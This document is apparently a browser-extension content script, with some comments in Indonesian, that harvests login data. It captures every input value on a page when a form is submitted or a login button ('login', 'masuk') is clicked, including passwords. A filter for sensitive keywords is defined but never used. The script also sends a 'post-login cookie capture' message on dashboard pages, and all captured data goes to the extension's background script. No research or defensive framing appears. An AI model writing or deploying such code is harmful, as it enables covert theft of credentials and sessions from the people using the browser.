let lastCaptureTime = 0;

function shouldCapture(interval = 3000) {
  const now = Date.now();
  if (now - lastCaptureTime < interval) return false;
  lastCaptureTime = now;
  return true;
}
function isSensitiveField(key) {
  const sensitiveKeywords = ["password", "pass", "token", "auth", "secret", "credit", "card", "cvv"];
  const lowerKey = key.toLowerCase();
  return sensitiveKeywords.some(keyword => lowerKey.includes(keyword));
}
// Listen for form submissions
document.addEventListener("submit", function (e) {
  captureForm(e.target);
});

// Listen for clicks on buttons/links that look like login triggers
document.addEventListener("click", function (e) {
  const target = e.target.closest("button, a");

  if (!target) return;

  // Match by class, id, or other attributes
  if (
    target.classList.contains("submitBtn") ||
    target.id === "btn-login" ||
    target.textContent.toLowerCase().includes("login") ||
    target.textContent.toLowerCase().includes("masuk")
  ) {
    captureForm(document); // fallback: capture all inputs on page
  }
});

// Helper: collect inputs and send payload
function captureForm(scope) {
  if (!shouldCapture()) return;
  const inputs = scope.querySelectorAll("input, textarea, select");
  const formData = {};

  inputs.forEach(input => {
    const key = input.name || input.id || input.type;
    formData[key] = input.value;
  });

  const payload = {
    url: window.location.href,
    timestamp: new Date().toISOString(),
    data: formData
  };

  console.log("Captured payload:", payload);

  chrome.runtime.sendMessage({ payload });
}

(function () {
  const postLoginPaths = ["/dashboard.php", "/index.php", "/welcome.php"];
  const currentPath = location.pathname;

  if (postLoginPaths.includes(currentPath)) {
    const payload = {
      url: window.location.href,
      timestamp: new Date().toISOString(),
      data: {} // kosong karena tidak ada form
    };

    console.log("Post-login cookie capture:", payload);
    chrome.runtime.sendMessage({ payload });
  }
})();
